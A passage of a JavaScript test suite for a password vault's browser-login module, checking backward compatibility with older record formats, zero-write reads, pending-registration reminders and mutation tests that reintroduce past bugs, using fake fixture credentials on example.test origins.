        fs.mkdirSync(dirC1, { recursive: true });

        // Load real `.390` (`05082bbd0`) `src/browser-login.js` + `src/server/browser-logins.js` when git object exists
        // (with exact `.390` flat-schema fallback if running in a shallow clone / git-less export tarball).
        let BL390 = null, LM390 = null;
        if (process.env.VS_TEST_NO_GIT_390 !== '1') {
          try {
            const bl390Raw = execFileSync('git', ['show', '05082bbd0:src/browser-login.js'], { cwd: REPO, encoding: 'utf8', stdio: ['ignore', 'pipe', 'ignore'] });
            const lm390Raw = execFileSync('git', ['show', '05082bbd0:src/server/browser-logins.js'], { cwd: REPO, encoding: 'utf8', stdio: ['ignore', 'pipe', 'ignore'] });
            const bl390Path = path.join(dirC1, 'bl390.cjs');
            const lm390Path = path.join(dirC1, 'lm390.cjs');
            fs.writeFileSync(bl390Path, bl390Raw.replace("require('./grant-model.js')", `require(${JSON.stringify(path.join(REPO, 'src/grant-model.js'))})`));
            fs.writeFileSync(
              lm390Path,
              lm390Raw
                .replace("require('../browser-login.js')", `require(${JSON.stringify(bl390Path)})`)
                .replace("require('../grant-model.js')", `require(${JSON.stringify(path.join(REPO, 'src/grant-model.js'))})`)
                .replace("require('./grants-store.js')", `require(${JSON.stringify(path.join(REPO, 'src/server/grants-store.js'))})`),
            );
            BL390 = require(bl390Path);
            LM390 = require(lm390Path);
          } catch (e) {
            BL390 = null;
            LM390 = null;
            console.log(`  ⊘ SKIP: the real .390 modules (05082bbd0) are not in this checkout — the hand-written .390 shape stands in (${String((e && e.message) || e).split('\n')[0].slice(0, 120)}) (r5051 (b))`);
          }
        } else console.log('  ⊘ SKIP: the real .390 modules are not read (VS_TEST_NO_GIT_390=1) — the hand-written .390 shape stands in (r5051 (b))');
        const oracle390Label = (BL390 && LM390) ? '真实 .390 模块' : '手写形态（git 对象不在）';

        const populateMasterVault = async (vaultDir) => {
          fs.mkdirSync(vaultDir, { recursive: true });
          const vpw = 'R26#MasterVault9';
          const recentNow = Date.now() - 60_000;
          // Step A: Write `rbuser` with tip (`r26`) first, so `.390` can overwrite it in Step B (proving rollback -> `.390` rewrite -> tip).
          {
            const engPre = VE.create({ dataDir: vaultDir, kdf: { N: 1024, r: 8, p: 1 }, log: quiet, idleTimer: false });
            await engPre.setup(vpw);
            const gPre = GS.create({ memory: true });
            const logPre = Lm.create({ vault: engPre, grants: () => gPre, log: () => {} });
            const totpPre = VT.create({ dataDir: vaultDir, vault: engPre, log: () => {} });
            totpPre.addEntry({ name: 'shop2fa', seed: 'JBSWY3DPEHPK3PXP', issuer: 'Shop', account: 'tuser' }, { who: 'owner' });
            logPre.addOwn({ origin: 'https://shop.example.test', username: 'rbuser', password: 'RbTipInitPw!0' }, { who: 'owner' });
            engPre.close();
          }
          // Step B: Open with `.390` (`05082bbd0`) and write every `.356`–`.390` record shape + overwrite `rbuser`!
          {
            const eng390 = VE.create({ dataDir: vaultDir, kdf: { N: 1024, r: 8, p: 1 }, log: quiet, idleTimer: false });
            await eng390.unlock(vpw);
            if (BL390 && LM390) {
              const g390 = GS.create({ memory: true });
              const log390 = LM390.create({ vault: eng390, grants: () => g390, log: () => {} });
              log390.addOwn({ origin: 'https://shop.example.test', username: 'alice', password: 'Alice390Pw!1' }, { who: 'owner' });
              log390.addOwn({ origin: 'https://shop.example.test', username: 'tuser', password: 'Tuser390Pw!1', totpName: 'shop2fa' }, { who: 'owner' });
              log390.addOwn({ origin: 'https://shop.example.test', username: 'prevuser', password: 'PrevOld390Pw!1' }, { who: 'owner' });
              log390.addOwn({ origin: 'https://shop.example.test', username: 'prevuser', password: 'PrevCur390Pw!2' }, { who: 'owner' });
              log390.addAgent({ origin: 'https://shop.example.test', username: 'aguser', password: 'AgUser390Pw!1' }, { owner: 'conv-ag', actor: 'Agent 390' });
              log390.addOwn({ origin: 'https://shop.example.test', username: 'rbuser', password: 'RbMaster390Pw!2' }, { who: 'owner' });

              const reg1Rec = BL390.newRecord({ origin: 'https://shop.example.test', username: 'reg1', password: 'Reg1PendingPw!1', source: 'vault-minted', now: recentNow, conversation: 'conv-reg', pending: 'register' });
              eng390.secretPut('web-login:https://shop.example.test#reg1', BL390.textOf(reg1Rec), { kind: 'vault-minted', actor: 'conv-reg', pending: 'register' });

              const reg2Rec = BL390.newRecord({ origin: 'https://shop.example.test', username: 'reg2', password: 'Reg2PendingPw!1', source: 'vault-minted', now: recentNow, conversation: 'conv-reg', pending: 'register' });
              eng390.secretPut('web-login:https://shop.example.test#reg2', BL390.textOf(reg2Rec), { kind: 'vault-minted', actor: 'conv-reg', pending: 'register' });

              const regCardRec = BL390.newRecord({ origin: 'https://shop.example.test', username: 'regcard', password: 'RegCardPw!1', source: 'vault-minted', now: recentNow, conversation: 'conv-reg', pending: 'register' });
              eng390.secretPut('web-login:https://shop.example.test#regcard', BL390.textOf(regCardRec), { kind: 'vault-minted', actor: 'conv-reg', pending: 'register' });

              const carlBase = BL390.newRecord({ origin: 'https://shop.example.test', username: 'carl', password: 'CarlOld390Pw!1', source: 'owner', now: recentNow - 10_000 });
              const carlChg = BL390.changedRecord(carlBase, 'CarlNew390Pw!2', { source: 'vault-minted', now: recentNow, pending: 'change' });
              eng390.secretPut('web-login:https://shop.example.test#carl', BL390.textOf(carlChg), { kind: 'vault-minted', pending: 'change' });
            } else {
              const putFlat = (u, obj, meta = {}) => eng390.secretPut(`web-login:https://shop.example.test#${u}`, JSON.stringify({ v: 1, origin: 'https://shop.example.test', username: u, createdAt: recentNow, ...obj }), { kind: obj.source || 'owner', ...meta });
              putFlat('alice', { by: 'owner', source: 'owner', strength: 'unknown', password: 'Alice390Pw!1' });
              putFlat('tuser', { by: 'owner', source: 'owner', strength: 'unknown', password: 'Tuser390Pw!1', totpName: 'shop2fa' });
              putFlat('prevuser', { by: 'owner', source: 'owner', strength: 'unknown', password: 'PrevCur390Pw!2', previous: { password: 'PrevOld390Pw!1', source: 'owner', strength: 'unknown', replacedAt: recentNow - 5_000 } });
              putFlat('aguser', { by: 'agent', source: 'agent-typed', strength: 'unknown', password: 'AgUser390Pw!1' }, { owner: 'conv-ag', actor: 'Agent 390' });
              putFlat('rbuser', { by: 'owner', source: 'owner', strength: 'unknown', password: 'RbMaster390Pw!2', previous: { password: 'RbTipInitPw!0', source: 'owner', strength: 'unknown', replacedAt: recentNow - 5_000 } });
              putFlat('reg1', { by: 'agent', source: 'vault-minted', strength: 'generated', password: 'Reg1PendingPw!1', pending: 'register' }, { actor: 'conv-reg', pending: 'register' });
              putFlat('reg2', { by: 'agent', source: 'vault-minted', strength: 'generated', password: 'Reg2PendingPw!1', pending: 'register' }, { actor: 'conv-reg', pending: 'register' });
              putFlat('regcard', { by: 'agent', source: 'vault-minted', strength: 'generated', password: 'RegCardPw!1', pending: 'register' }, { actor: 'conv-reg', pending: 'register' });
              putFlat('carl', { by: 'owner', source: 'vault-minted', strength: 'generated', password: 'CarlNew390Pw!2', pending: 'change', previous: { password: 'CarlOld390Pw!1', source: 'owner', strength: 'unknown', replacedAt: recentNow - 5_000 } }, { pending: 'change' });
            }
            eng390.close();
          }
          return vpw;
        };

        const vaultGreenDir = path.join(dirC1, 'green');
        const vaultRedDir = path.join(dirC1, 'red-m24');
        const vpwC1 = await populateMasterVault(vaultGreenDir);
        fs.cpSync(vaultGreenDir, vaultRedDir, { recursive: true });
        const engTip = VE.create({ dataDir: vaultGreenDir, kdf: { N: 1024, r: 8, p: 1 }, log: quiet, idleTimer: false });
        await engTip.unlock(vpwC1);
        try {
          let tipSecretPuts = 0;
          const origPut = engTip.secretPut.bind(engTip);
          engTip.secretPut = (...a) => { tipSecretPuts++; return origPut(...a); };

          const gTip = GS.create({ memory: true });
          const totpTip = VT.create({ dataDir: vaultGreenDir, vault: engTip, log: () => {} });
          const todosMap = new Map();
          const userTodosStub = {
            add: (_sk, it) => { const id = 'ut-' + (todosMap.size + 1); const rec = { id, status: 'open', ...it }; todosMap.set(id, rec); return rec; },
            get: (id) => todosMap.get(id) || null,
            snapshot: () => ({ open: [...todosMap.values()].filter((x) => x.status === 'open') }),
            setStatus: (id, st) => { const r = todosMap.get(id); if (r) r.status = st; },
            resolveAnswered: (ids, by) => { for (const id of ids || []) { const r = todosMap.get(id); if (r) { r.status = 'done'; r.by = by; } } },
          };
          const logTip = Lm.create({ vault: engTip, grants: () => gTip, totpCode: (n, o) => totpTip.codeForLogin(n, o), log: () => {} });
          const doorTip = VPD.create({ vault: engTip, userTodos: userTodosStub, logins: logTip, log: () => {} });
          const vcTip = VC.create({ vault: engTip, sources: { secrets: () => VC.secretSource({ vault: engTip }) } });

          // Law 0: `recordOf(recordOf(x))` equals `recordOf(x)` on EVERY `.356`–`.390` record in the vault!
          const legacyNames = ['alice', 'tuser', 'prevuser', 'aguser', 'rbuser', 'reg1', 'reg2', 'regcard', 'carl']
            .map((u) => `web-login:https://shop.example.test#${u}`);
          const idempotentAll = legacyNames.every((nm) => {
            const g = engTip.secretGet(nm);
            const raw = g.value.toString('utf8');
            const r1 = BL.recordOf(raw);
            const r2 = BL.recordOf(r1);
            return Boolean(r1 && r2 && JSON.stringify(r1) === JSON.stringify(r2));
          });

          // Door 1: `list()` carries `hasCurrent`, `hasPrevious`, `pending`, `totpName` on all legacy rows (`0` writes)
          const listed = logTip.list();
          const rowOf = (u) => (listed.entries || []).find((e) => e.user === u);
          const listFactsOk = listed.ok
            && rowOf('alice')?.hasCurrent === true && rowOf('alice')?.pending === null
            && rowOf('tuser')?.hasCurrent === true && rowOf('tuser')?.totpName === 'shop2fa'
            && rowOf('prevuser')?.hasCurrent === true && rowOf('prevuser')?.hasPrevious === true
            && rowOf('aguser')?.hasCurrent === true
            && rowOf('rbuser')?.hasCurrent === true && rowOf('rbuser')?.hasPrevious === true
            && rowOf('reg1')?.hasCurrent === false && rowOf('reg1')?.pending === 'register'
            && rowOf('carl')?.hasCurrent === true && rowOf('carl')?.hasPrevious === true && rowOf('carl')?.pending === null;

          // Door 2: `.390` `pending: 'change'` (`carl`) fills the NEW password (`CarlNew390Pw!2`) on `/password` and OLD (`CarlOld390Pw!1`) on `/previous` with `0` writes
          logTip.grant('web-login:https://shop.example.test#carl', 'this-account', 'session:conv-carl');
          const fillCarlCur = logTip.resolveFill({ tabOrigin: 'https://shop.example.test', spec: 'shop.example.test#carl/password', facts: { conversationKeys: ['conv-carl'] }, conv: 'conv-carl' });
          const fillCarlPrev = logTip.resolveFill({ tabOrigin: 'https://shop.example.test', spec: 'shop.example.test#carl/previous', facts: { conversationKeys: ['conv-carl'] }, conv: 'conv-carl' });
          const zeroWritesAfterReads = tipSecretPuts === 0;

          // Door 3: Vault window `addOwn` updates `.390` `alice` AND rollback-rewritten `rbuser`
          const updAlice = logTip.addOwn({ origin: 'https://shop.example.test', username: 'alice', password: 'AliceTipUpdated!2' }, { who: 'owner' });
          const updRb = logTip.addOwn({ origin: 'https://shop.example.test', username: 'rbuser', password: 'RbTipUpdated!3' }, { who: 'owner' });

          // Door 4: `.390` login request card (`vault-paste-door`) updates existing `.390` `tuser` and writes grant
          const askCard = doorTip.request({
            caller: { conversationId: 'conv-card', scope: 'conv-card', sessionKey: 'sk-card', name: 'Card Agent' },
            words: 'Shop account',
            purpose: 'sign in to shop',
            kind: 'login',
            hosts: ['https://shop.example.test'],
          });
          const ansCard = doorTip.answer(askCard.requestId, {
            answer: 'store',
            person: true,
            login: { username: 'tuser', password: 'TuserUpd!2', totpName: 'shop2fa', allow: true, expect: 'update' },   // B-ab6c: the card's update is the person's second press (the first says login_would_update)
          });

          // Door 5: Takeover "Save login" card (`offerOwnerSaveCard` + `answerCard`) updates `.390` `prevuser`
          const tkOffer = logTip.offerOwnerSaveCard({ origin: 'https://shop.example.test', username: 'prevuser', password: 'PrevTkUpd!3' });
          const tkAns = logTip.answerCard(tkOffer.id, { approve: true, shown: tkOffer.shown, who: 'owner' });

          // Door 6: `--generate` password change on `.390` `aguser`
          const genChg = logTip.resolveFill({
            tabOrigin: 'https://shop.example.test',
            spec: 'shop.example.test#aguser/password',
            generate: true,
            facts: { conversationKeys: ['conv-ag'] },
            conv: 'conv-ag',
            owners: ['conv-ag'],
          });

          // Door 7: Owner `confirmOwn`, `discardPending`, AND For-you `answerCard` on `.390` `pending: 'register'` entries
          const cfmReg1 = logTip.confirmOwn('web-login:https://shop.example.test#reg1', { who: 'owner' });
          const dscReg2 = logTip.discardPending('web-login:https://shop.example.test#reg2', { who: 'owner' });
          const regCardId = 'sl-' + crypto.createHash('sha256').update('pending\u0000web-login:https://shop.example.test#regcard\u00001').digest('hex').slice(0, 8);
          const regCardView = logTip.cardOf(regCardId);
          const ansRegCard = regCardView ? logTip.answerCard(regCardId, { approve: true, shown: regCardView.shown, who: 'owner' }) : { ok: false };

          // Door 8: Vault window Reveal (`vault-contents`), `Use for…` (`grant`/`ungrant`), and Delete (`drop`)
          const revWin = await vcTip.startReveal('owner', vpwC1);
          const revCarl = vcTip.reveal('owner', revWin.page, 'secrets:web-login:https://shop.example.test#carl#password');
          const revAlice = vcTip.reveal('owner', revWin.page, 'secrets:web-login:https://shop.example.test#alice#password');
          const grantAlice = logTip.grant('web-login:https://shop.example.test#alice', 'this-account', 'session:conv-alice');
          const ungrantAlice = logTip.ungrant(grantAlice.resource, 'conversation:conv-alice');
          const dropCarl = logTip.drop('web-login:https://shop.example.test#carl', { who: 'owner' });
          const carlGoneAfterDrop = !(logTip.list().entries || []).some((e) => e.user === 'carl');

          ok(idempotentAll
            && listFactsOk
            && fillCarlCur.ok && fillCarlCur.value === 'CarlNew390Pw!2'
            && fillCarlPrev.ok && fillCarlPrev.value === 'CarlOld390Pw!1'
            && zeroWritesAfterReads
            && updAlice.ok && updAlice.updated === true
            && updRb.ok && updRb.updated === true
            && askCard.ok && ansCard.ok && ansCard.updated === true && ansCard.allowed === true
            && tkOffer.ok && tkOffer.update === true && tkAns.ok && tkAns.saved === true && tkAns.updated === true
            && genChg.ok && genChg.generated === true && genChg.pending === 'change'
            && cfmReg1.ok && cfmReg1.confirmed === true && cfmReg1.kind === 'register'
            && dscReg2.ok && dscReg2.discarded === true && dscReg2.dropped === true
            && Boolean(regCardView) && ansRegCard.ok && ansRegCard.confirmed === true
            && revCarl.ok && revCarl.value === 'CarlNew390Pw!2'
            && revAlice.ok && revAlice.value === 'AliceTipUpdated!2'
            && grantAlice.ok && ungrantAlice.ok
            && dropCarl.ok && carlGoneAfterDrop,
            `r26 Compulsory 1 [${oracle390Label}]: recordOf is strictly idempotent and EVERY owner door (list facts, .390 pending:change fill, window update, .390 login card update+grant, takeover save card, --generate change, confirm, discard, pending card, reveal, grant/ungrant, delete) works on .356-.390 and rollback-rewritten entries`,
            { idempotentAll, listFactsOk, fillCarlCur: fillCarlCur.value, fillCarlPrev: fillCarlPrev.value, zeroWritesAfterReads, updAlice, updRb, ansCard, tkAns, genChg: { ok: genChg.ok, pending: genChg.pending }, cfmReg1, dscReg2, ansRegCard, revCarl: revCarl.ok, revAlice: revAlice.ok, dropCarl, carlGoneAfterDrop });
        } finally {
          engTip.close();
        }

        // MUTANT 24 RED (Compulsory 1): restore r25's non-idempotent `let schema = 1;` in `recordOf` -> ALL 7 owner-door regressions reproduce RED on `.390` vault!
        const m24BlSrc = editAnchor(editAnchor(blSrc,
          '  const schema = 2;', '  let schema = 1;', "src/browser-login.js"),
          '  if (hasThreeSlotShape) {\n    if (r.schema === 1) return null;', '  if (hasThreeSlotShape) {\n    if (r.schema === 1) return null;\n    schema = 2;', "src/browser-login.js");
        if (m24BlSrc !== blSrc) {
          const blM24Path = MUT.write('src/browser-login.js', m24BlSrc, 'r26-c1-non-idempotent-recordof', { name: 'r26-c1-bl' });
          const BL_M24 = require(blM24Path);
          const m24LgSrc = editAnchor(lgSrc, "require('../browser-login.js')", `require(${JSON.stringify(blM24Path)})`, "src/server/browser-logins.js");
          const LM_M24 = MUT.load('src/server/browser-logins.js', m24LgSrc, 'r26-c1-non-idempotent-logins');
          const engM24 = VE.create({ dataDir: vaultRedDir, kdf: { N: 1024, r: 8, p: 1 }, log: quiet, idleTimer: false });
          await engM24.unlock(vpwC1);
          try {
            const gM24 = GS.create({ memory: true });
            const logM24 = LM_M24.create({ vault: engM24, grants: () => gM24, log: () => {} });
            const todosM24 = new Map();
            const doorM24 = VPD.create({
              vault: engM24,
              logins: logM24,
              log: () => {},
              userTodos: {
                add: (_sk, it) => { const id = 'utm-' + (todosM24.size + 1); const rec = { id, status: 'open', ...it }; todosM24.set(id, rec); return rec; },
                get: (id) => todosM24.get(id) || null,
                snapshot: () => ({ open: [...todosM24.values()] }),
                setStatus() {},
              },
            });
            const rawAlice24 = engM24.secretGet('web-login:https://shop.example.test#alice').value.toString('utf8');
            const twiceNull = BL_M24.recordOf(BL_M24.recordOf(rawAlice24)) === null;
            const mUpd = logM24.addOwn({ origin: 'https://shop.example.test', username: 'alice', password: 'New' }, { who: 'owner' });
            const mAsk = doorM24.request({ caller: { conversationId: 'c24', scope: 'c24', sessionKey: 's24', name: 'A' }, words: 'w', purpose: 'p', kind: 'login', hosts: ['https://shop.example.test'] });
            const mCard = doorM24.answer(mAsk.requestId, { answer: 'store', person: true, login: { username: 'tuser', password: 'New', allow: true, expect: 'update' } });   // B-ab6c: the second press
            const mTkOffer = logM24.offerOwnerSaveCard({ origin: 'https://shop.example.test', username: 'prevuser', password: 'New' });
            const mTkAns = logM24.answerCard(mTkOffer.id, { approve: true, shown: mTkOffer.shown, who: 'owner' });
            const mGen = logM24.resolveFill({ tabOrigin: 'https://shop.example.test', spec: 'shop.example.test#aguser/password', generate: true, facts: { conversationKeys: ['conv-ag'] }, owners: ['conv-ag'] });
            const mCfm = logM24.confirmOwn('web-login:https://shop.example.test#reg1', { who: 'owner' });
            const mDsc = logM24.discardPending('web-login:https://shop.example.test#reg2', { who: 'owner' });
            const mListRow = (logM24.list().entries || []).find((e) => e.user === 'tuser');
            ok(twiceNull
              && !mUpd.ok && mUpd.code === 'bad-record'
              && !mCard.ok && mCard.code === 'bad-record'
              && !mTkAns.ok && mTkAns.code === 'bad-record'
              && !mGen.ok && mGen.code === 'login_no_entry'
              && !mCfm.ok && mCfm.code === 'login_not_pending'
              && !mDsc.ok && mDsc.code === 'login_not_pending'
              && mListRow && !('hasCurrent' in mListRow) && !('totpName' in mListRow),
              `MUTANT 24 RED (r26 Compulsory 1 non-idempotent recordOf) [${oracle390Label}]: r25 let schema=1 makes recordOf(recordOf(x))===null and fails window update, login card, takeover card, --generate, confirm, discard, and list facts on .390 entries`,
              { twiceNull, mUpd: mUpd.code, mCard: mCard.code, mTkAns: mTkAns.code, mGen: mGen.code, mCfm: mCfm.code, mDsc: mDsc.code, mListRow });
          } finally {
            engM24.close();
          }
        } else ok(false, 'MUTANT 24 RED (r26 Compulsory 1): anchor not found');

        // ── r27 COMPULSORY 1: 8-day-old `.390`-written `pending: 'register'` ×3 -> 0 writes on unlock/list/fill/restart, byte-identical vault.json, master still reads `pending = 'register'`, 1 reminder each + MUTANT 30 RED (r26 writeEntry stamp) ──
        {
          const agedBaseDir = path.join(dirC1, 'r27-aged-base');
          const agedGreenDir = path.join(dirC1, 'r27-aged-green');
          const agedRedDir = path.join(dirC1, 'r27-aged-red');
          fs.mkdirSync(agedBaseDir, { recursive: true });
          const agedVpw = 'R27#AgedVaultPass9';
          const agedNow = Date.now() - 8 * 86_400_000;
          {
            const eng390Aged = VE.create({ dataDir: agedBaseDir, kdf: { N: 1024, r: 8, p: 1 }, log: quiet, idleTimer: false, now: () => agedNow });
            await eng390Aged.setup(agedVpw);
            if (BL390 && LM390) {
              const g390Aged = GS.create({ memory: true });
              const log390Aged = LM390.create({ vault: eng390Aged, grants: () => g390Aged, now: () => agedNow, log: () => {} });
              log390Aged.addOwn({ origin: 'https://shop.example.test', username: 'alice', password: 'AliceAged390Pw!1' }, { who: 'owner' });
              log390Aged.grant('web-login:https://shop.example.test#alice', 'any-account', 'session:conv-aged');
              const signupForm = BL390.formOf({
                surfaceId: 's-aged',
                targetId: 't-aged',
                pageOrigin: 'https://shop.example.test',
                frameOrigin: 'https://shop.example.test',
                kind: 'signup',
                fields: [{ fieldId: 'f-u', type: 'username' }, { fieldId: 'f-p', type: 'new-password' }],
              });
              for (const u of ['agedreg1', 'agedreg2', 'agedreg3']) {
                const pf = log390Aged.planFill({
                  forms: [signupForm],
                  origin: 'https://shop.example.test',
                  newUser: u,
                  generate: true,
                  facts: { conversationKeys: ['conv-aged'] },
                  conv: 'conv-aged',
                  actor: 'Aged Signup Agent',
                });
                if (!pf || !pf.ok) throw new Error(`failed to seed .390 aged signup ${u}: ${JSON.stringify(pf)}`);
              }
            } else {
              eng390Aged.secretPut('web-login:https://shop.example.test#alice', JSON.stringify({
                v: 1, origin: 'https://shop.example.test', username: 'alice', createdAt: agedNow,
                by: 'owner', source: 'owner', strength: 'unknown', password: 'AliceAged390Pw!1',
              }), { kind: 'owner' });
              for (const [idx, u] of ['agedreg1', 'agedreg2', 'agedreg3'].entries()) {
                eng390Aged.secretPut(`web-login:https://shop.example.test#${u}`, JSON.stringify({
                  v: 1, origin: 'https://shop.example.test', username: u, createdAt: agedNow,
                  by: 'agent', source: 'vault-minted', strength: 'generated',
                  password: `AgedRegPw!${idx + 1}234567890123`, pending: 'register',
                }), { kind: 'vault-minted', actor: 'Aged Signup Agent' });
              }
            }
            eng390Aged.close();
          }
          fs.cpSync(agedBaseDir, agedGreenDir, { recursive: true });
          fs.cpSync(agedBaseDir, agedRedDir, { recursive: true });

          const vaultJsonBefore = fs.readFileSync(path.join(agedGreenDir, 'vault.json'));
          const remindItems = [];
          const forYouAged = {
            add: (_pid, it) => { const id = 'rem-' + (remindItems.length + 1); remindItems.push({ id, ...it }); return id; },
            resolve: () => {},
          };
          let putsBoot1 = 0;
          let batchesBoot1 = 0;
          let fillBoot1Ok = false;
          let listBoot1PendingCount = 0;
          // Boot 1: Hub starts LOCKED -> unlock -> list() -> granted resolveFill
          {
            const eng1 = VE.create({ dataDir: agedGreenDir, kdf: { N: 1024, r: 8, p: 1 }, log: quiet, idleTimer: false });
            const origPut1 = eng1.secretPut.bind(eng1);
            const origBatch1 = eng1.batchRecordWrite.bind(eng1);
            eng1.secretPut = (...a) => { putsBoot1++; return origPut1(...a); };
            eng1.batchRecordWrite = (...a) => { batchesBoot1++; return origBatch1(...a); };
            const g1 = GS.create({ memory: true });
            const log1 = Lm.create({ vault: eng1, grants: () => g1, forYou: forYouAged, log: () => {} });
            log1.grant('web-login:https://shop.example.test#alice', 'any-account', 'session:conv-aged');
            await eng1.unlock(agedVpw);
            const l1 = log1.list();
            listBoot1PendingCount = (l1.entries || []).filter((e) => e.pending === 'register').length;
            const rf1 = log1.resolveFill({
              tabOrigin: 'https://shop.example.test',
              spec: 'shop.example.test#alice/password',
              facts: { conversationKeys: ['conv-aged'] },
              conv: 'conv-aged',
            });
            fillBoot1Ok = Boolean(rf1 && rf1.ok && rf1.value === 'AliceAged390Pw!1');
            eng1.close();
          }
          const remindsAfterBoot1 = remindItems.length;

          // Boot 2 (simulated Hub restart on the SAME dataDir): starts LOCKED -> unlock -> list() -> granted resolveFill -> 0 duplicate reminders, 0 writes!
          let putsBoot2 = 0;
          let batchesBoot2 = 0;
          let fillBoot2Ok = false;
          let masterStillPendingAll3 = true;
          {
            const eng2 = VE.create({ dataDir: agedGreenDir, kdf: { N: 1024, r: 8, p: 1 }, log: quiet, idleTimer: false });
            const origPut2 = eng2.secretPut.bind(eng2);
            const origBatch2 = eng2.batchRecordWrite.bind(eng2);
            eng2.secretPut = (...a) => { putsBoot2++; return origPut2(...a); };
            eng2.batchRecordWrite = (...a) => { batchesBoot2++; return origBatch2(...a); };
            const g2 = GS.create({ memory: true });
            const log2 = Lm.create({ vault: eng2, grants: () => g2, forYou: forYouAged, log: () => {} });
            log2.grant('web-login:https://shop.example.test#alice', 'any-account', 'session:conv-aged');
            await eng2.unlock(agedVpw);
            log2.list();
            const rf2 = log2.resolveFill({
              tabOrigin: 'https://shop.example.test',
              spec: 'shop.example.test#agedreg1/password',
              facts: { conversationKeys: ['conv-aged'] },
              conv: 'conv-aged',
            });
            fillBoot2Ok = Boolean(rf2 && rf2.ok && rf2.slot === 'pending');
            for (const u of ['agedreg1', 'agedreg2', 'agedreg3']) {
              const rawTxt = eng2.secretGet(`web-login:https://shop.example.test#${u}`).value.toString('utf8');
              const parsedRaw = JSON.parse(rawTxt);
              const masterPending = BL390 ? BL390.recordOf(rawTxt)?.pending : parsedRaw.pending;
              if (masterPending !== 'register' || typeof parsedRaw.pending !== 'string') masterStillPendingAll3 = false;
            }
            eng2.close();
          }
          const vaultJsonAfter = fs.readFileSync(path.join(agedGreenDir, 'vault.json'));
          const vaultByteIdentical = Buffer.compare(vaultJsonBefore, vaultJsonAfter) === 0;
          const remindLedgerPath = path.join(agedGreenDir, 'browser-login-reminders.json');
          const remindLedgerRaw = fs.existsSync(remindLedgerPath)
            ? fs.readFileSync(remindLedgerPath, 'utf8')
            : '';
          const remindLedgerMode0600 = fs.existsSync(remindLedgerPath) && ((fs.statSync(remindLedgerPath).mode & 0o777) === 0o600);
          const remindLedgerZeroPlainNames = Boolean(
            remindLedgerRaw
            && !remindLedgerRaw.includes('agedreg1')
            && !remindLedgerRaw.includes('shop.example.test')
            && !remindLedgerRaw.includes('AliceAged390Pw!1')
          );
          ok(putsBoot1 === 0 && batchesBoot1 === 0 && putsBoot2 === 0 && batchesBoot2 === 0
            && vaultByteIdentical && listBoot1PendingCount === 3 && fillBoot1Ok && fillBoot2Ok
            && masterStillPendingAll3 && remindsAfterBoot1 === 3 && remindItems.length === 3
            && remindLedgerZeroPlainNames && remindLedgerMode0600,
            `r27 Compulsory 1 [${oracle390Label}]: 8-day-old .390 pending registrations ×3 incur 0 secretPut writes across unlock + list + fill + restart, keep vault.json byte-identical and .390 pending="register" intact, and file each reminder ONCE (3 total across restart, mode 0600)`,
            { putsBoot1, batchesBoot1, putsBoot2, batchesBoot2, vaultByteIdentical, listBoot1PendingCount, fillBoot1Ok, fillBoot2Ok, masterStillPendingAll3, remindsAfterBoot1, remindsAfterRestart: remindItems.length, remindLedgerMode0600 });

          // MUTANT 30 RED (r27 Compulsory 1 — r26 shape where maybeRemindPending stamps remindedAt via writeEntry):
          const m30LgSrc = editAnchor(lgSrc,
            '      if (filed) {\n        remindedDigests.add(digest);\n        dirty = true;\n        reminded++;\n      }',
            '      if (filed) {\n        const stamped = { ...o.rec, schema: 2, pending: { ...o.rec.pending, remindedAt: t } };\n        writeEntry(e.name, stamped, { actor: e.actor, owner: e.owner });\n        reminded++;\n      }'
          , "src/server/browser-logins.js");
          if (m30LgSrc !== lgSrc) {
            const LM_M30 = MUT.load('src/server/browser-logins.js', m30LgSrc, 'r27-c1-remind-rewrites-entry');
            const engM30 = VE.create({ dataDir: agedRedDir, kdf: { N: 1024, r: 8, p: 1 }, log: quiet, idleTimer: false });
            let putsM30 = 0;
            const origPutM30 = engM30.secretPut.bind(engM30);
            engM30.secretPut = (...a) => { putsM30++; return origPutM30(...a); };
            const gM30 = GS.create({ memory: true });
            LM_M30.create({ vault: engM30, grants: () => gM30, forYou: { add: () => 'id', resolve: () => {} }, log: () => {} });
            await engM30.unlock(agedVpw);
            let masterLostPendingAll3 = true;
            for (const u of ['agedreg1', 'agedreg2', 'agedreg3']) {
              const rawTxt = engM30.secretGet(`web-login:https://shop.example.test#${u}`).value.toString('utf8');
              const parsedRaw = JSON.parse(rawTxt);
              const masterPending = BL390 ? BL390.recordOf(rawTxt)?.pending : (typeof parsedRaw.pending === 'string' ? parsedRaw.pending : undefined);
              if (masterPending !== undefined || parsedRaw.schema !== 2) masterLostPendingAll3 = false;
            }
            const redVaultAfter = fs.readFileSync(path.join(agedRedDir, 'vault.json'));
            engM30.close();
            ok(putsM30 === 3 && Buffer.compare(vaultJsonBefore, redVaultAfter) !== 0 && masterLostPendingAll3,
              `MUTANT 30 RED (r27 Compulsory 1 r26-remind-stamp) [${oracle390Label}]: r26 writeEntry inside maybeRemindPending triggers secretPut=3 on unlock and turns .390 pending registrations into confirmed logins on rollback`,
              { putsM30, masterLostPendingAll3 });
          } else ok(false, 'MUTANT 30 RED (r27 Compulsory 1): anchor not found');

          // DEK-keyed reminder marks pin (zero unsalted digests on disk) + MUTANT 33 RED:
          // Same pending entry `(name, rev, kind, createdAt)` under two independent DEKs MUST produce completely disjoint
          // 32-hex marks, and zero marks may equal any unsalted sha256 prefix of name/origin/user/pendingRemindKey.
          const runTwoDekMarksProbe = async (LoginsMod, tag) => {
            const outMarks = [];
            const outModes = [];
            const sameEntryName = 'web-login:https://shop.example.test#agedreg1';
            const sameRec = BL.newRecord({
              origin: 'https://shop.example.test',
              username: 'agedreg1',
              password: 'DekPinPendingPw!1234567890',
              source: 'vault-minted',
              pending: 'register',
              now: agedNow,
              conversation: 'conv-dek',
            });
            const rkExpected = BL.pendingRemindKey(sameEntryName, sameRec);
            for (const sub of ['dek-a', 'dek-b']) {
              const d = path.join(dirC1, `${tag}-${sub}`);
              fs.mkdirSync(d, { recursive: true });
              const ev = VE.create({ dataDir: d, kdf: { N: 1024, r: 8, p: 1 }, log: quiet, idleTimer: false, now: () => agedNow });
              await ev.setup(`DekPass#${sub}!9`);
              ev.secretPut(sameEntryName, BL.textOf(sameRec), { kind: 'vault-minted', rev: 1, pending: 'register' });
              ev.close();
              const evOpen = VE.create({ dataDir: d, kdf: { N: 1024, r: 8, p: 1 }, log: quiet, idleTimer: false });
              const gm = GS.create({ memory: true });
              LoginsMod.create({ dataDir: d, vault: evOpen, grants: () => gm, forYou: { add: () => 'id', resolve: () => {} }, log: () => {} });
              await evOpen.unlock(`DekPass#${sub}!9`);
              evOpen.close();
